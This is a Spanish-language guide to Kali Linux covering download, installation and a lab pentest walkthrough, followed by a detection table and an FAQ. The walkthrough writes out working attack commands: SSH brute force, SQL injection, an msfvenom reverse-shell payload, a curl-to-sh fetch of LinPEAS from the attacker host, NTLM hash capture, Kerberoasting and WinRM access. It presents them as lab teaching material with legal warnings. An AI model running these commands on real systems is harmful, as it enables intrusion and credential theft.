---
title: "Kali Linux: qué es, descarga, instalación y cómo usarla"
description: "Kali Linux: qué versión descargar, cómo instalarla en PC, VirtualBox o USB y los comandos para un pentest de red, desde el escaneo hasta Active Directory."
image: /kali-linux-distribuzione-pentest-ethical-hacking.webp
draft: false
date: 2027-01-01
categories:
  - guides-resources
subcategories:
  - concetti
tags:
  - Kali Linux
  - Penetration Testing
  - Ethical Hacking
  - Offensive Security
  - Security Tools
slug: kali-linux
keyword: kali linux
ai_label: translated
---
Kali Linux es una distribución de Linux gratuita, basada en Debian y desarrollada por Offensive Security para pentesting, análisis forense y estudio de la seguridad. La forma más sencilla de empezar es la máquina virtual ya lista: la descargas, la abres en VirtualBox o VMware y entras con `kali` / `kali`. Bastan 2 GB de RAM para el escritorio, mejor 8 si usas Burp Suite. Los comandos de aquí valen para Kali 2026.4, la última versión a 31 de diciembre de 2026.

## ¿Qué es Kali Linux y para qué sirve?

Kali reúne en un solo sistema cientos de herramientas de seguridad ya configuradas. Nació en 2013 después de BackTrack y la mantiene la misma organización que otorga las certificaciones OSCP, OSEP y OSWE. Se usa para:

- pentest de redes, aplicaciones web y sistemas, con la autorización del propietario;
- evaluación de vulnerabilidades, es decir, encontrar y clasificar las debilidades;
- **análisis forense e ingeniería inversa** de discos, memoria y programas;
- **CTF y estudio** en plataformas como HackTheBox y TryHackMe.

No está pensada como sistema de uso diario, y los desarrolladores la desaconsejan a quien no conoce Linux. Puedes empezar igualmente si la usas en una máquina virtual y antes aprendes los comandos Linux esenciales.

Tres cosas que conviene saber desde el principio:

- **Es legal** instalarla y usarla. Atacar sistemas ajenos sin permiso es delito: en España rige el artículo 197 bis del Código Penal.
- **No te hace anónimo**: no oculta la dirección IP.
- **No te convierte en hacker**: elegir la herramienta y entender el resultado sigue siendo cosa tuya.

> Usa estas herramientas solo en sistemas tuyos, en un laboratorio o con una autorización por escrito.

## Descargar Kali Linux: qué versión elegir

Solo desde la [web oficial](https://www.kali.org/get-kali/) de Kali. Si estás empezando, elige **Virtual Machines**; para instalarla en un disco, descarga la ISO **Installer**.

| Dónde quieres usarla | Qué descargar | Qué saber antes |
| --- | --- | --- |
| VirtualBox, VMware, Hyper-V | Virtual Machines | La opción adecuada para empezar |
| Disco del PC | ISO Installer de 64 bits | Hacen falta 20 GB; la instalación guiada borra el disco |
| Memoria USB | ISO Live Boot | Al reiniciar pierdes los cambios, si no preparas la persistencia |
| Windows, sin VirtualBox | Kali para WSL | Nada de ataques Wi-Fi |
| Mac con chip Apple | ISO Installer ARM64 | Se ejecuta en una máquina virtual, por ejemplo con UTM |
| Raspberry Pi | Imagen ARM de tu modelo | Se escribe en una microSD de al menos 16 GB |
| Teléfono Android | Kali NetHunter | Las funciones dependen del root |

Antes de usar la Kali Linux ISO, comprueba que esté íntegra. En Linux y macOS:

```bash
shasum -a 256 kali-linux-2026.4-installer-amd64.iso
```

En Windows:

```cmd
certutil -hashfile kali-linux-2026.4-installer-amd64.iso sha256
```

El resultado debe ser idéntico a la huella indicada en la web. Si cambia aunque sea un solo carácter, descarga de nuevo el archivo. Para asegurarte de que la lista de huellas también viene realmente de Kali, comprueba su firma: con la clave oficial ya importada, `gpg --verify SHA256SUMS.gpg SHA256SUMS` debe responder «Good signature».

## ¿Cómo instalar Kali Linux en mi PC?

Depende de dónde la quieras: en una máquina virtual, en una memoria USB, en el disco o en Windows con WSL.

### VirtualBox y VMware: la máquina ya lista

1. Extrae el archivo descargado con 7-Zip.
2. En VirtualBox pulsa **Añadir** y elige el archivo `.vbox`. En VMware pulsa **Open a Virtual Machine** y elige el archivo `.vmx`.
3. Asigna al menos 2 GB de RAM.
4. Arranca y entra con el usuario `kali` y la contraseña `kali`.
5. Crea un snapshot: si rompes algo, vuelves atrás en un minuto.

Si la máquina no arranca, activa la virtualización (Intel VT-x o AMD-V) en la BIOS; si la pantalla da problemas, desactiva la aceleración 3D.

Para las pruebas Wi-Fi en máquina virtual hace falta un adaptador USB que admita modo monitor e inyección de paquetes.

### Kali Linux live: la versión portátil en USB

Hace falta una memoria USB de al menos 8 GB, que se borrará. Abre Etcher, elige la ISO Live con **Flash from file**, indica la memoria con **Select target** y pulsa **Flash!**. Después reinicia y elige la memoria desde el menú de arranque. Si el equipo la rechaza, desactiva Secure Boot en la configuración del firmware.

Para conservar archivos y configuración hace falta una partición de persistencia, que hay que crear aparte; luego, al arrancar, elige **Live USB Persistence**.

### ¿Cómo instalar Kali Linux en Windows con WSL?

Abre PowerShell como administrador:

```powershell
wsl --install --distribution kali-linux
```

Reinicia el equipo: en el primer arranque Kali te pide crear usuario y contraseña. El sistema es mínimo, así que las herramientas se añaden después, con los metapaquetes. Empieza por la terminal; si quieres también el escritorio, en WSL 2 está Win-KeX:

```bash
sudo apt update
sudo apt install -y kali-win-kex
kex --win -s
```

### Kali Linux en Docker

Si ya tienes Docker, un comando te abre una terminal de Kali en pocos segundos:

```bash
docker run --tty --interactive kalilinux/kali-rolling
```

La imagen está casi vacía: dentro del contenedor instala las herramientas que necesites, por ejemplo `apt update && apt -y install kali-linux-headless`. Sirve para una prueba rápida desde terminal. Para el escritorio, el Wi-Fi o un laboratorio completo, sigue siendo mejor la máquina virtual.

### Instalación en disco y arranque dual con Windows

Guarda antes tus archivos en otro sitio: un error en las particiones puede borrarlo todo. Para conservar también Windows, desactiva el inicio rápido, libera al menos 20 GB y en el Installer elige la opción guiada que usa el mayor espacio contiguo. Secure Boot hay que desactivarlo, porque el kernel de Kali no está firmado. Cuando aparezca la pregunta sobre GRUB, indica tú el disco: sin este paso Kali no arranca.

### Kali Linux en español: cambiar idioma y teclado

No hace falta una ISO distinta para cada idioma: en el Installer eliges el idioma en la primera pantalla. En la máquina ya lista el teclado es americano, y se cambia así:

```bash
sudo dpkg-reconfigure keyboard-configuration
sudo dpkg-reconfigure locales
```

En el segundo menú selecciona `es_ES.UTF-8` (configuración regional) y reinicia. Idioma del sistema y distribución del teclado son dos elecciones distintas: puedes cambiar una sin tocar la otra.

### Mac y MacBook Pro

Con un chip Apple crea una máquina virtual en UTM, elige **Virtualize** y usa la ISO Installer ARM64. Con un procesador Intel hace falta en cambio la imagen de 64 bits para PC.

### Kali Linux en Android y smartphones: NetHunter

| Edición | Qué hace falta | Qué obtienes |
| --- | --- | --- |
| Rootless | Sin root | Terminal, paquetes de Kali y escritorio |
| Lite | Teléfono con root | Además, app NetHunter y Metasploit con base de datos |
| Completa | Root y kernel para tu modelo | Además, inyección Wi-Fi y ataques HID, en los que el teléfono se hace pasar por un teclado |

Empieza por la Rootless, que funciona sin root y no hace perder la garantía: los pasos están en la [documentación de NetHunter](https://www.kali.org/docs/nethunter/). El root, en cambio, reduce las protecciones y puede hacer que pierdas la garantía.

## Cómo usar Kali Linux: primeros pasos

### Contraseña predeterminada y cómo actualizar Kali Linux

La contraseña `kali` es pública: cámbiala enseguida y después actualiza el sistema.

```bash
passwd
sudo apt update && sudo apt -y full-upgrade
```

Repite la actualización con regularidad, pero no durante una prueba en curso. Para saber qué versión tienes:

```bash
grep VERSION /etc/os-release
```

La 2026.4 salió el 24 de diciembre de 2026 con el kernel 7.2 y cinco herramientas nuevas. Si ya tienes Kali no hace falta una ISO nueva: basta el comando de actualización.

### Instalar las herramientas que faltan

Un metapaquete instala un grupo entero de herramientas. En WSL empieza por el predeterminado:

```bash
sudo apt install -y kali-linux-default
```

Para una sola categoría usa `kali-tools-web`, `kali-tools-passwords`, `kali-tools-wireless` o `kali-tools-forensics`. Evita `kali-linux-everything`: ocupa mucho espacio y ralentiza cada actualización.

## Herramientas de Kali Linux: cuál usar en cada fase

Parte de la pregunta, no de la herramienta. El orden sigue las fases de un ataque de la Cyber Kill Chain.

- **¿Qué está expuesto?** [Nmap](/es/articulos/nmap/) encuentra hosts y puertos; [Shodan](/es/articulos/shodan/) muestra lo que ya es visible en Internet.
- **¿Hay vulnerabilidades conocidas?** OpenVAS y [Nessus](/es/articulos/nessus/) las buscan con escaneos automáticos; los resultados hay que verificarlos. Nessus no está en los repositorios de Kali: se descarga de la web de Tenable.
- **¿La aplicación web es segura?** [Burp Suite](/es/articulos/burp-suite/) sirve para examinar y modificar las peticiones, SQLmap para comprobar las inyecciones SQL.
- **¿Aguantan las contraseñas?** [Hashcat](/es/articulos/hashcat/) y John the Ripper trabajan sobre los hashes, Hydra prueba los accesos a los servicios de red.
- **¿Se puede explotar la vulnerabilidad?** Metasploit Framework reúne exploits y payloads.
- **¿Qué pasa por la red?** [Wireshark](/es/articulos/wireshark/) analiza el tráfico; Bettercap y Ettercap simulan un ataque man-in-the-middle en laboratorio.
- **¿Hasta dónde se llega después del acceso?** Impacket trabaja con los protocolos de Windows; NetExec, el sucesor de CrackMapExec, prueba credenciales y permisos en muchos hosts a la vez; Ligolo-ng y ProxyChains llegan a las redes internas.
- **¿Qué ha pasado en una máquina?** Autopsy examina los discos, Volatility 3 la memoria.
- **¿Qué hace un binario?** Ghidra y GDB sirven para la ingeniería inversa.

## Comandos de Kali Linux: un pentest paso a paso

Aquí tienes la cadena completa, desde el primer contacto hasta la red interna. `192.0.2.10` es el objetivo y `192.0.2.50` es tu Kali: pon tus direcciones. Las máquinas de laboratorio adecuadas son las vulnerables a propósito, en una red **Host-only** de VirtualBox, que nadie alcanza desde fuera.

![Del escaneo al dominio](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDUzNyIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtLYWxpIHwgTcOhcXVpbmEgb2JqZXRpdm8gfCBDb250cm9sYWRvciBkZSBkb21pbmlvJnF1b3Q7LCAmcXVvdDsxICZndDsgMiB8IEVzY2FuZW8gZGUgcHVlcnRvcyB5IHNlcnZpY2lvcyZxdW90OywgJnF1b3Q7MSAmZ3Q7IDIgfCBFeHBsb2l0IG8gY29udHJhc2XDsWEgZW5jb250cmFkYSZxdW90OywgJnF1b3Q7MiAmZ3Q7IDEgfCBSZXZlcnNlIHNoZWxsJnF1b3Q7LCAmcXVvdDsxICZndDsgMyB8IFNvbGljaXR1ZCBkZSB0aWNrZXRzJnF1b3Q7LCAmcXVvdDszICZndDsgMSB8IEhhc2ggcGFyYSBwcm9iYXIgY29uIEhhc2hjYXQmcXVvdDtdXSI+CiAgPGRlZnM+CiAgICA8bWFya2VyIGlkPSJhcnJvdyIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmZmZmZiIvPgogICAgPC9tYXJrZXI+CiAgICA8bWFya2VyIGlkPSJhcnJvd1JlZCIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmMDEwMyIvPgogICAgPC9tYXJrZXI+CiAgPC9kZWZzPgogIDxyZWN0IHdpZHRoPSI1NjAiIGhlaWdodD0iNTM3IiBmaWxsPSIjNmIwMDAxIi8+CiAgPGxpbmUgeDE9IjEwMS4zMzMiIHkxPSIxMDAiIHgyPSIxMDEuMzMzIiB5Mj0iNTI1IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPGxpbmUgeDE9IjI4MCIgeTE9IjEwMCIgeDI9IjI4MCIgeTI9IjUyNSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxsaW5lIHgxPSI0NTguNjY3IiB5MT0iMTAwIiB4Mj0iNDU4LjY2NyIgeTI9IjUyNSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxyZWN0IHg9IjY4LjExNDMiIHk9IjExNCIgd2lkdGg9IjI0NS4xMDUiIGhlaWdodD0iNTgiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMTkwLjY2NyIgeT0iMTM2IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4xLiBFc2NhbmVvIGRlIHB1ZXJ0b3MgeTwvdGV4dD4KICA8dGV4dCB4PSIxOTAuNjY3IiB5PSIxNTkiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPnNlcnZpY2lvczwvdGV4dD4KICA8bGluZSB4MT0iMTAxLjMzMyIgeTE9IjE4NiIgeDI9IjI3NiIgeTI9IjE4NiIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iNzMuMTIxOSIgeT0iMjEwIiB3aWR0aD0iMjM1LjA5IiBoZWlnaHQ9IjU4IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjE5MC42NjciIHk9IjIzMiIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+Mi4gRXhwbG9pdCBvIGNvbnRyYXNlw7FhPC90ZXh0PgogIDx0ZXh0IHg9IjE5MC42NjciIHk9IjI1NSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+ZW5jb250cmFkYTwvdGV4dD4KICA8bGluZSB4MT0iMTAxLjMzMyIgeTE9IjI4MiIgeDI9IjI3NiIgeTI9IjI4MiIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMTAzLjM2IiB5PSIzMDYiIHdpZHRoPSIxNzQuNjEzIiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjE5MC42NjciIHk9IjMyOCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+My4gUmV2ZXJzZSBzaGVsbDwvdGV4dD4KICA8bGluZSB4MT0iMjgwIiB5MT0iMzU1IiB4Mj0iMTA1LjMzMyIgeTI9IjM1NSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMTY5Ljk2NyIgeT0iMzc5IiB3aWR0aD0iMjIwLjA2NyIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjQwMSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+NC4gU29saWNpdHVkIGRlIHRpY2tldHM8L3RleHQ+CiAgPGxpbmUgeDE9IjEwMS4zMzMiIHkxPSI0MjgiIHgyPSI0NTQuNjY3IiB5Mj0iNDI4IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIxMTUuMjY4IiB5PSI0NTIiIHdpZHRoPSIzMjkuNDY0IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iNDc0IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj41LiBIYXNoIHBhcmEgcHJvYmFyIGNvbiBIYXNoY2F0PC90ZXh0PgogIDxsaW5lIHgxPSI0NTguNjY3IiB5MT0iNTAxIiB4Mj0iMTA1LjMzMyIgeTI9IjUwMSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMjAiIHk9IjI0IiB3aWR0aD0iMTYyLjY2NyIgaGVpZ2h0PSI3NiIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iMTAxLjMzMyIgeT0iNjkiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPkthbGk8L3RleHQ+CiAgPHJlY3QgeD0iMTk4LjY2NyIgeT0iMjQiIHdpZHRoPSIxNjIuNjY3IiBoZWlnaHQ9Ijc2IiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPk3DoXF1aW5hPC90ZXh0PgogIDx0ZXh0IHg9IjI4MCIgeT0iODEuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+b2JqZXRpdm88L3RleHQ+CiAgPHJlY3QgeD0iMzc3LjMzMyIgeT0iMjQiIHdpZHRoPSIxNjIuNjY3IiBoZWlnaHQ9Ijc2IiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSI0NTguNjY3IiB5PSI1Ni41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj5Db250cm9sYWRvcjwvdGV4dD4KICA8dGV4dCB4PSI0NTguNjY3IiB5PSI4MS41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj5kZSBkb21pbmlvPC90ZXh0Pgo8L3N2Zz4K)

### Escaneo: encontrar máquinas, puertos y servicios

```bash
# Máquinas encendidas en la red
sudo nmap -sn 192.0.2.0/24
# Todos los puertos TCP, luego los detalles solo de los abiertos
sudo nmap -p- -oA ports 192.0.2.10
sudo nmap -sC -sV -p 21,80,445 -oA services 192.0.2.10
# Exploits públicos para la versión encontrada
searchsploit "vsftpd 2.3.4"
```

`-sV` reconoce programa y versión, `-sC` lanza los scripts básicos, `-oA` guarda todo en un archivo. Un resultado de searchsploit es una hipótesis: la distribución puede haber corregido ya el fallo sin cambiar el número de versión. Las demás opciones están en la guía de [Nmap](/es/articulos/nmap/).

### Ataque a un sitio web

Busca primero las páginas ocultas y luego prueba los parámetros. Las listas de palabras están en `/usr/share/seclists`, tras `sudo apt install seclists`.

```bash
# Páginas y carpetas ocultas
ffuf -u http://192.0.2.10/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -e .php,.bak -fc 404
# Archivos peligrosos y configuraciones débiles
nikto -host http://192.0.2.10
# Inyección SQL: lista de las bases de datos, a partir de una petición guardada con Burp Suite
sqlmap -r request.txt --batch --dbs
```

Un `.bak` suele ser la copia de un archivo PHP con la contraseña de la base de datos dentro. Las pruebas a mano se hacen con [Burp Suite](/es/articulos/burp-suite/); el resto está en la guía de SQLmap.

### Ataque a las contraseñas

```bash
# La lista rockyou se extrae una sola vez
sudo gunzip /usr/share/wordlists/rockyou.txt.gz
# Intentos de acceso por SSH, cuatro a la vez, parar al encontrar la primera contraseña correcta
hydra -l admin -P /usr/share/wordlists/rockyou.txt -t 4 -f ssh://192.0.2.10
# Hashes ya obtenidos: la búsqueda se hace en tu ordenador
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
john --show hashes.txt
```

Hydra hace ruido y puede bloquear cuentas: comprueba antes el límite de intentos. John y [Hashcat](/es/articulos/hashcat/), en cambio, trabajan en tu equipo y el objetivo no se entera.

### Exploit y reverse shell

Una **reverse shell** es una terminal del objetivo que se conecta contigo. Preparas el archivo, te pones a la escucha y lo haces ejecutar en la máquina de laboratorio.

```bash
# Archivo para Linux que se conecta a tu Kali por el puerto 4444
msfvenom -p linux/x64/shell_reverse_tcp LHOST=192.0.2.50 LPORT=4444 -f elf -o shell.elf
# Escucha en tu Kali
nc -lvnp 4444
# Comparte la carpeta actual por web, para descargar el archivo desde el objetivo
python3 -m http.server 8000
```

Si la versión encontrada tiene un módulo listo, Metasploit lo hace todo solo: `msfconsole -q`, luego `search`, `use`, `set RHOSTS` y `run`.

### Escalada de privilegios: de usuario a root

Una vez dentro, casi siempre eres un usuario normal. Estos comandos, lanzados en el objetivo, buscan el camino para ser root:

```bash
# Quién eres y qué puedes lanzar como root
id
sudo -l
# Programas que se ejecutan con los permisos del propietario
find / -perm -4000 -type f 2>/dev/null
# Comprobación automática: LinPEAS, descargado desde tu Kali
curl http://192.0.2.50:8000/linpeas.sh | sh
```

LinPEAS se instala con `sudo apt install peass` y está en `/usr/share/peass/linpeas`: arranca el servidor web desde esa carpeta. En rojo y amarillo marca los caminos más probables.

### Windows y Active Directory

```bash
# Captura de hashes NetNTLMv2 en la red
sudo responder -I eth0 -v
# Carpetas compartidas legibles con un usuario encontrado
nxc smb 192.0.2.0/24 -u user -p 'Password1' --shares
# Kerberoasting: tickets de servicio, para probarlos después con Hashcat
impacket-GetUserSPNs lab.local/user:'Password1' -dc-ip 192.0.2.20 -request
# Mapa de rutas hacia Domain Admin
bloodhound-python -d lab.local -u user -p 'Password1' -ns 192.0.2.20 -c All --zip
# Terminal remota, si el usuario puede usar WinRM
evil-winrm -i 192.0.2.10 -u user -p 'Password1'
```

El orden es el de un ataque real: primero un usuario cualquiera, luego los servicios con contraseñas débiles, por último el camino hacia el administrador del dominio. Cada paso tiene su guía: Responder, Impacket y NetExec, el sucesor de CrackMapExec.

Si desde la máquina comprometida se ve otra red, Ligolo-ng o ProxyChains te llevan dentro. Al final anota comando, hora y resultado: sin eso no se puede redactar el informe.

## Cómo detectar los ataques hechos con Kali y defenderse

No se bloquea Kali: se reconoce lo que hacen sus herramientas, que también funcionan en otros lugares.

| Ataque | Qué ves en los logs | Primera defensa |
| --- | --- | --- |
| Escaneo | Un solo origen toca muchos puertos o muchos hosts | Reducir los servicios expuestos y actualizar el resto |
| Fuerza bruta | Muchos accesos fallidos y luego uno correcto | Autenticación de varios factores y límite de intentos |
| Ataque web | Ráfagas de parámetros anómalos y errores | Corregir la aplicación y filtrar las peticiones |
| Man-in-the-middle | La dirección MAC del gateway cambia | Dynamic ARP Inspection en los switches |
| Captura de hashes NTLM | Respuestas LLMNR y NBT-NS inesperadas | Desactivar los dos protocolos, aprovechados por Responder |

Recoge los logs en un punto central y prueba las alertas con un escaneo autorizado: si no salta nada, la regla hay que corregirla. Para practicar desde el lado de la defensa está **Kali Purple**, una ISO aparte con herramientas como Suricata, Zeek y Elastic Security.

Protege también tu Kali, que contiene credenciales e informes. Este comando muestra los puertos a la escucha y el programa que los abre:

```bash
sudo ss -tulpn
```

## Preguntas frecuentes sobre Kali Linux

### ¿Puedo usar Kali Linux como sistema principal?

Puedes, pero no conviene: está hecha para pruebas, no para el uso diario. Mantén tu sistema y abre Kali en una máquina virtual.

### ¿Qué es mejor, Kali Linux, Parrot OS o Ubuntu?

Kali, si vas a preparar las certificaciones de Offensive Security o a hacer pentesting. Parrot OS tiene herramientas parecidas y se adapta mejor al uso general. Ubuntu sirve para aprender Linux.

### ¿Bastan 4 GB de RAM en el equipo?

Para la Live desde USB, sí. Para una máquina virtual son pocos, porque los comparte con el sistema que la aloja.

### ¿Por qué los hackers usan Kali Linux?

Porque es muy habitual en pentesting y formación, aunque no es obligatoria: las mismas herramientas funcionan en otras distribuciones.

### ¿Hace falta saber programar?

Para empezar, no: primero hace falta manejar la terminal y entender de redes. Bash y Python se vuelven útiles para automatizar un control o entender un exploit.

## Fuentes

- [Kali Linux: imágenes oficiales, instalación y requisitos](https://www.kali.org/get-kali/)
- [Kali Linux: notas de la versión, para quién es, usuarios y metapaquetes](https://www.kali.org/docs/introduction/should-i-use-kali-linux/)
- [Kali NetHunter: ediciones para Android](https://www.kali.org/docs/nethunter/)
